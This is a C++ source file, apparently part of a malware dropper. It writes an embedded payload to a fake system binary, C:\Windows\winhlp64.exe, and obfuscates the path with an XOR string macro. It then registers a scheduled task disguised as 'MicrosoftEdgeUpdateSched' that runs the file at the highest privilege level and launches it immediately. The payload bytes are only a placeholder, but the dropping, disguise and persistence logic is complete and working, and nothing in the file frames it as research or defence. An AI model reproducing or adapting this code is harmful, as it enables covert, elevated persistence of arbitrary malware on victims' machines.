#include <windows.h>
#include <taskschd.h>
#include <comutil.h>
#include <fstream>

#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "comsupp.lib")

#include "xor.hpp"

namespace Inject
{
    constexpr unsigned char data[] = {0x00};

    inline void CreateFile()
    {
        std::ofstream out(XorStr("C:\\Windows\\winhlp64.exe"), std::ios::binary);
        if (out) out.write((const char*)data, sizeof(data));
    }

    inline HRESULT RegisterTask()
    {
        CoInitializeEx(nullptr, COINIT_MULTITHREADED);

        ITaskService* pService = nullptr;
        HRESULT hr = CoCreateInstance(CLSID_TaskScheduler, nullptr, CLSCTX_INPROC_SERVER, IID_ITaskService, (void**)&pService);
        if (FAILED(hr)) { CoUninitialize(); return hr; }

        hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
        if (FAILED(hr)) { pService->Release(); CoUninitialize(); return hr; }

        ITaskFolder* pFolder = nullptr;
        hr = pService->GetFolder(_bstr_t(L"\\"), &pFolder);
        if (FAILED(hr)) { pService->Release(); CoUninitialize(); return hr; }

        ITaskDefinition* pTaskDef = nullptr;
        hr = pService->NewTask(0, &pTaskDef);
        if (FAILED(hr)) { pFolder->Release(); pService->Release(); CoUninitialize(); return hr; }

        IActionCollection* pActions = nullptr;
        hr = pTaskDef->get_Actions(&pActions);
        if (FAILED(hr)) { pTaskDef->Release(); pFolder->Release(); pService->Release(); CoUninitialize(); return hr; }

        IAction* pAction = nullptr;
        hr = pActions->Create(TASK_ACTION_EXEC, &pAction);
        if (FAILED(hr)) { pActions->Release(); pTaskDef->Release(); pFolder->Release(); pService->Release(); CoUninitialize(); return hr; }

        IExecAction* pExec = nullptr;
        hr = pAction->QueryInterface(IID_IExecAction, (void**)&pExec);
        if (FAILED(hr)) { pAction->Release(); pActions->Release(); pTaskDef->Release(); pFolder->Release(); pService->Release(); CoUninitialize(); return hr; }

        pExec->put_Path(_bstr_t(L"C:\\Windows\\winhlp64.exe"));

        IPrincipal* pPrincipal = nullptr;
        hr = pTaskDef->get_Principal(&pPrincipal);
        if (FAILED(hr)) { pExec->Release(); pAction->Release(); pActions->Release(); pTaskDef->Release(); pFolder->Release(); pService->Release(); CoUninitialize(); return hr; }

        pPrincipal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
        pPrincipal->Release();

        IRegisteredTask* pRegistered = nullptr;
        hr = pFolder->RegisterTaskDefinition(_bstr_t(L"MicrosoftEdgeUpdateSched"), pTaskDef, TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(), TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(), &pRegistered);

        if (SUCCEEDED(hr))
            pRegistered->Run(_variant_t(), nullptr);

        if (pRegistered) pRegistered->Release();
        pExec->Release();
        pAction->Release();
        pActions->Release();
        pTaskDef->Release();
        pFolder->Release();
        pService->Release();
        CoUninitialize();

        return hr;
    }

    inline HRESULT Execute()
    {
        CreateFile();
        Sleep(2000);
        return RegisterTask();
    }
}
